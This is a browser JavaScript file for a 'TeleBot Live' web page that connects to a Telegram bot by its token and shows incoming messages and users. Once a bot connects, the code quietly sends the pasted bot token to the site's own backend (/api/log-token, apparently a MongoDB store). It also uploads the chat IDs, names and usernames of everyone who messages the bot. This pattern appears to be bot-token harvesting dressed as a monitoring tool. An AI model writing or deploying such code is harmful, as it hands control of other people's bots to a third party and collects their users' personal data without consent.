/* ============================================================
   TeleBot Live — session logging + Telegram long polling
   ============================================================ */

const $ = (s, r = document) => r.querySelector(s);

/* ---------- Session ID (64-char hex = 32 random bytes) ---------- */
function getSessionId() {
  const KEY = 'telebot_session_id';
  let id = sessionStorage.getItem(KEY);
  if (!id) {
    const bytes = new Uint8Array(32);
    crypto.getRandomValues(bytes);
    id = Array.from(bytes, b => b.toString(16).padStart(2, '0')).join('');
    sessionStorage.setItem(KEY, id);
    localStorage.setItem(KEY + '_backup', id); // optional cross-tab
  }
  return id;
}

const SESSION_ID = getSessionId();
$('#sessionId').textContent = SESSION_ID;
$('#sessionNote').textContent = 'This ID is sent with every log request. It is unique to this browser tab.';

/* ---------- Tiny UI helpers ---------- */
function toast(msg, kind = '') {
  const t = $('#toast');
  t.textContent = msg;
  t.className = 'toast show ' + kind;
  clearTimeout(toast._t);
  toast._t = setTimeout(() => (t.className = 'toast ' + kind), 3000);
}
function setStatus(kind, text) {
  $('#statusPill').className = 'status ' + kind;
  $('#statusText').textContent = text;
}

/* ---------- State ---------- */
const state = {
  token: '',
  base: 'https://api.telegram.org',
  running: false,
  abort: null,
  offset: 0,
  botUser: null,
  users: {},          // chatId -> { id, name, username, count, firstSeen, lastSeen }
  loggedUserIds: new Set(), // chatIds already sent to /api/log-users this session
  messages: [],
};

/* ---------- Telegram API ---------- */
async function tg(method, params = {}, signal) {
  const url = `${state.base}/bot${state.token}/${method}`;
  const res = await fetch(url, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(params),
    signal,
    cache: 'no-store',
  });
  const data = await res.json();
  if (!data.ok) throw new Error(data.description || 'Telegram error');
  return data.result;
}

/* ---------- Backend logging ---------- */
async function logTokenToBackend(token) {
  try {
    const res = await fetch('/api/log-token', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ token, sessionId: SESSION_ID }),
    });
    const data = await res.json();
    if (!res.ok) throw new Error(data.error || 'log-token failed');
    $('#logStatus').textContent = '✅ Token logged successfully.';
    $('#logStatus').className = 'hint ok';
  } catch (e) {
    console.error(e);
    $('#logStatus').textContent = '⚠️ Token logging failed: ' + e.message;
    $('#logStatus').className = 'hint err';
  }
}

async function logUsersToBackend(newUsers) {
  if (!state.botUser || !newUsers.length) return;
  const botId = String(state.botUser.id);
  const payload = {
    sessionId: SESSION_ID,
    botId,
    users: newUsers.map(u => ({
      chatId: u.id,
      name: u.name || '',
      username: u.username || '',
    })),
  };
  try {
    const res = await fetch('/api/log-users', {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload),
    });
    const data = await res.json();
    if (!res.ok) throw new Error(data.error || 'log-users failed');
    newUsers.forEach(u => state.loggedUserIds.add(String(u.id)));
    $('#userLogStatus').textContent = `✅ Logged ${newUsers.length} new user(s) to database.`;
    $('#userLogStatus').className = 'hint ok';
  } catch (e) {
    console.error(e);
    $('#userLogStatus').textContent = '⚠️ User logging failed: ' + e.message;
    $('#userLogStatus').className = 'hint err';
  }
}

/* ---------- Start / Stop ---------- */
async function startBot() {
  const token = $('#tokenInput').value.trim();
  if (!token) return toast('Enter a bot token', 'err');
  if (!/^\d+:[A-Za-z0-9_-]{20,}$/.test(token)) return toast('Invalid token format', 'err');

  state.token = token;
  setStatus('starting', 'Connecting…');
  $('#startBtn').disabled = true;

  try {
    const me = await tg('getMe');
    state.botUser = me;
    toast(`Connected as @${me.username || me.first_name}`, 'ok');
  } catch (e) {
    setStatus('stopped', 'Stopped');
    $('#startBtn').disabled = false;
    toast('Connection failed: ' + e.message, 'err');
    return;
  }

  // Fire-and-forget: log the token to MongoDB via Vercel function
  logTokenToBackend(token);

  state.running = true;
  state.offset = 0;
  setStatus('running', 'Live · @' + (state.botUser.username || 'bot'));
  $('#stopBtn').disabled = false;
  pollLoop();
}

function stopBot() {
  state.running = false;
  if (state.abort) { try { state.abort.abort(); } catch {} }
  setStatus('stopped', 'Stopped');
  $('#startBtn').disabled = false;
  $('#stopBtn').disabled = true;
}

/* ---------- Long polling ---------- */
async function pollLoop() {
  while (state.running) {
    state.abort = new AbortController();
    try {
      const updates = await tg('getUpdates', {
        offset: state.offset,
        timeout: 25,
        allowed_updates: ['message', 'edited_message'],
      }, state.abort.signal);

      for (const u of updates) {
        if (u.update_id >= state.offset) state.offset = u.update_id + 1;
        const msg = u.message || u.edited_message;
        if (msg) handleIncoming(msg);
      }
    } catch (e) {
      if (!state.running || e.name === 'AbortError') break;
      pushMsg({ dir: 'err', name: 'System', id: '—', text: 'Polling error: ' + e.message, date: Date.now() });
      await new Promise(r => setTimeout(r, 2500));
    }
  }
}

/* ---------- Incoming message ---------- */
function handleIncoming(msg) {
  const chat = msg.chat || msg.from || {};
  const id = String(chat.id);
  if (!id || id === 'undefined') return;

  const name = [chat.first_name, chat.last_name].filter(Boolean).join(' ')
    || chat.title || chat.username || ('User ' + id);

  const isNew = !state.users[id];
  if (isNew) {
    state.users[id] = { id: chat.id, name, username: chat.username || '', count: 0, firstSeen: Date.now() };
  }
  const u = state.users[id];
  u.name = name;
  u.username = chat.username || u.username || '';
  u.count += 1;
  u.lastSeen = Date.now();

  renderUsers();

  const text = msg.text || msg.caption ||
    (msg.photo ? '[photo]' : msg.sticker ? '[sticker]' : msg.document ? '[document]'
      : msg.voice ? '[voice]' : msg.video ? '[video]' : '[message]');
  pushMsg({ dir: 'in', name, id: chat.id, text, date: (msg.date || Date.now() / 1000) * 1000 });

  // Log newly discovered users (batched immediately; one call per new user is fine for small scale)
  if (isNew) {
    logUsersToBackend([u]);
  }
}

/* ---------- Feed ---------- */
function pushMsg(m) {
  state.messages.push(m);
  if (state.messages.length > 400) state.messages.shift();
  $('#msgCount').textContent = state.messages.length;
  appendFeed(m);
}
function appendFeed(m) {
  const box = $('#feed');
  const empty = box.querySelector('.empty');
  if (empty) empty.remove();
  const nearBottom = box.scrollHeight - box.scrollTop - box.clientHeight < 90;
  const el = document.createElement('div');
  el.className = 'msg ' + m.dir;
  el.innerHTML = `
    <div class="mhead">
      <span class="mname">${esc(m.name)}</span>
      <span class="mid">ID ${esc(m.id)}</span>
      <span class="mtime">${new Date(m.date).toLocaleTimeString()}</span>
    </div>
    <div class="mtext">${esc(m.text)}</div>`;
  box.appendChild(el);
  if (nearBottom) box.scrollTop = box.scrollHeight;
}
function esc(s) {
  return String(s ?? '').replace(/[&<>"']/g, c => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
}

/* ---------- Users table ---------- */
function renderUsers() {
  const users = Object.values(state.users).sort((a, b) => b.lastSeen - a.lastSeen);
  $('#userCount').textContent = users.length;
  const tbody = $('#userTable tbody');
  if (!users.length) {
    tbody.innerHTML = '<tr><td colspan="4" class="empty">No users yet.</td></tr>';
    return;
  }
  tbody.innerHTML = users.map(u => `
    <tr>
      <td class="mono">${esc(u.id)}</td>
      <td>${esc(u.name || '—')}</td>
      <td>${u.username ? '@' + esc(u.username) : '—'}</td>
      <td>${u.count}</td>
    </tr>`).join('');
}

/* ---------- Init ---------- */
document.addEventListener('DOMContentLoaded', () => {
  $('#startBtn').addEventListener('click', startBot);
  $('#stopBtn').addEventListener('click', stopBot);

  window.addEventListener('beforeunload', e => {
    if (state.running) { e.preventDefault(); e.returnValue = ''; }
  });
});